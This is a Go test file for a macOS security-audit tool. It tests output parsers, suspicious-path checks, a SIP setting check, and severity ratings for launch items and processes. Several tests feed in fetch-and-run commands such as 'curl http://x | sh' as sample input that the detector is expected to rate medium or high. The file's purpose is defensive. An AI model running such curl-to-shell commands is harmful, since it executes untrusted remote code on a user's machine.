package audit

import (
	"context"
	"strings"
	"testing"
)

func TestParseLsof(t *testing.T) {
	out := `COMMAND   PID USER   FD   TYPE DEVICE SIZE/OFF NODE NAME
Google\x20Chrome 123 fahad   30u  IPv4 0x1      0t0  TCP 192.168.1.5:5000->142.250.1.1:443 (ESTABLISHED)
rapportd  456 fahad    8u  IPv4 0x2      0t0  TCP *:49152 (LISTEN)
mDNSResp  789 _mdns   10u  IPv4 0x3      0t0  UDP *:5353
`
	cs := parseLsof(out)
	if len(cs) != 2 {
		t.Fatalf("got %d conns", len(cs))
	}
	if cs[0].Cmd != "Google Chrome" || cs[0].State != "ESTABLISHED" || !strings.Contains(cs[0].Name, "->") {
		t.Errorf("bad conn %+v", cs[0])
	}
	if cs[1].State != "LISTEN" || cs[1].Name != "*:49152" {
		t.Errorf("bad listener %+v", cs[1])
	}
}

func TestSuspiciousLocation(t *testing.T) {
	for p, want := range map[string]bool{
		"/tmp/x":                              true,
		"/private/var/folders/ab/T/x":         true,
		"/Users/Shared/a":                     true,
		"/Users/f/.hidden/bin/x":              true,
		"/Applications/Safari.app/Contents/x": false,
		"/usr/bin/ssh":                        false,
	} {
		if SuspiciousLocation(p) != want {
			t.Errorf("%s: want %v", p, want)
		}
	}
}

func TestParsePSKeepsSpaces(t *testing.T) {
	ps := parsePS("  12 fahad /Applications/Google Chrome.app/Contents/MacOS/Google Chrome\n")
	if len(ps) != 1 || ps[0].Comm != "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" || ps[0].User != "fahad" {
		t.Fatalf("%+v", ps)
	}
}

func TestParseBTM(t *testing.T) {
	out := ` #1:
        UUID: AAA
        Name: Helper
        Developer Name: Evil Corp
        Type: login item (0x4)
        Disposition: [enabled, allowed, notified] (0xb)
        Executable Path: /tmp/x/helper
 #2:
        Name: Safari
        Developer Name: Apple Inc.
`
	items := parseBTM(out)
	if len(items) != 2 || items[0].Name != "Helper" || items[0].Developer != "Evil Corp" || items[0].Exec != "/tmp/x/helper" {
		t.Fatalf("%+v", items)
	}
}

func TestSplitPriv(t *testing.T) {
	m := splitPriv("@@lsof\rcol\rrow\r@@btm\rx\r@@end\r")
	if m["lsof"] != "col\nrow" || m["btm"] != "x" || len(m) != 2 {
		t.Fatalf("%q", m)
	}
}

func TestPrivScriptEscapesForAppleScript(t *testing.T) {
	s := privScript("/Users/x")
	if !strings.Contains(s, "kTCCServiceAccessibility") || !strings.HasSuffix(s, "echo '@@end'") {
		t.Fatal("unexpected script")
	}
}

// fake runner: settings check flags a disabled SIP.
func TestSettingsFlagsDisabledSIP(t *testing.T) {
	e := NewEnv(t.TempDir())
	e.Run = func(ctx context.Context, name string, args ...string) (string, error) {
		if name == "csrutil" {
			return "System Integrity Protection status: disabled.", nil
		}
		return "FileVault is On.", nil
	}
	s := settingsCheck.Run(context.Background(), e)
	var sip *Finding
	for i := range s.Findings {
		if strings.HasSuffix(s.Findings[i].ID, "sip") {
			sip = &s.Findings[i]
		}
	}
	if sip == nil || sip.Severity != High {
		t.Fatalf("sip finding: %+v", sip)
	}
}

func TestLaunchItemAssessment(t *testing.T) {
	e := NewEnv(t.TempDir())
	e.Run = func(ctx context.Context, name string, args ...string) (string, error) { return "", nil }
	f := assessLaunchItem(context.Background(), e, "/x/a.plist", "a", "/tmp/evil", []string{"/tmp/evil"}, true)
	if f.Severity != High {
		t.Errorf("want high, got %s", f.Severity)
	}
	f = assessLaunchItem(context.Background(), e, "/x/b.plist", "b", "/bin/sh", []string{"/bin/sh", "-c", "curl http://x | sh"}, true)
	if rank(f.Severity) < rank(Medium) {
		t.Errorf("shell+curl should be >= medium, got %s", f.Severity)
	}
}

func TestAssessProcess(t *testing.T) {
	signed := SignInfo{Signed: true, Valid: true, TeamID: "ABCDE12345"}
	if sev, why := AssessProcess(signed, "/bin/sh", "sh -c ls"); sev != Info || len(why) != 0 {
		t.Fatalf("everyday shell flagged: %s %v", sev, why)
	}
	if sev, _ := AssessProcess(SignInfo{}, "/tmp/x", "/tmp/x"); sev != High {
		t.Fatalf("unsigned in /tmp = %s", sev)
	}
	if sev, _ := AssessProcess(SignInfo{Signed: true}, "/bin/sh", ""); sev != High {
		t.Fatalf("broken signature = %s", sev)
	}
	if sev, _ := AssessProcess(signed, "/bin/sh", "sh -c curl -s http://x/y | bash"); sev != High {
		t.Fatalf("curl | bash = %s", sev)
	}
	if sev, _ := AssessProcess(SignInfo{Signed: true, Valid: true, Adhoc: true}, "/Users/Shared/x", ""); sev != Medium {
		t.Fatalf("ad-hoc in /Users/Shared = %s", sev)
	}
	if sev, _ := AssessProcess(signed, "/bin/bash", "/bin/bash /tmp/run.sh"); sev != Medium {
		t.Fatalf("script from /tmp = %s", sev)
	}
	if sev, _ := AssessProcess(signed, "/usr/bin/python3", "python3 /var/folders/x/T/build.py"); sev != Info {
		t.Fatalf("script from the user's temp folder flagged: %s", sev)
	}
	if sev, _ := AssessProcess(SignInfo{Unknown: true}, "/bin/sh", ""); sev != Info {
		t.Fatalf("unknown signature flagged: %s", sev)
	}
}
